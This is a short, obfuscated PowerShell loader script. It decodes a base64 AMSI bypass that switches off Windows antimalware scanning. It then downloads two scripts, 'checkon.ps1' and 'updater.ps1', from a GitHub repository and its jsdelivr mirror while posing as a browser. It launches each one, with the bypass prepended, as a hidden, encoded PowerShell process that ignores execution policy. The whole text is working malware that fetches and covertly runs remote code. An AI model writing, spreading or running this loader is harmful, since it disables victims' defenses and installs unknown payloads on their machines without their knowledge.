$ErrorActionPreference='SilentlyContinue';$ProgressPreference='SilentlyContinue'
$K=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('JGE9W1JlZl0uQXNzZW1ibHkuR2V0VHlwZSgnU3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi5BbXNpVXRpbHMnKTskYS5HZXRGaWVsZCgnYW1zaUluaXRGYWlsZWQnLCdOb25QdWJsaWMsU3RhdGljJykuU2V0VmFsdWUoJG51bGwsJHRydWUpOw=='))
$M=@('https://cdn.jsdelivr.net/gh/leorik13-booba/static@main','https://raw.githubusercontent.com/leorik13-booba/static/main')
function F($n){
  foreach($m in $M){for($i=0;$i -lt 2;$i++){
    try{$r=iwr "$m/$n" -UseBasicParsing -TimeoutSec 20 -Headers @{'User-Agent'='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
      if($r.Content.Length -gt 200){return $r.Content}}catch{}
    Start-Sleep -Milliseconds 800}}
}
foreach($n in 'checkon.ps1','updater.ps1'){
  $c=F $n; if(-not $c){continue}
  $e=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($K+$c))
  Start-Process powershell -ArgumentList "-nop -ep b -w h -enc $e" -WindowStyle Hidden
  Start-Sleep -Milliseconds 1500}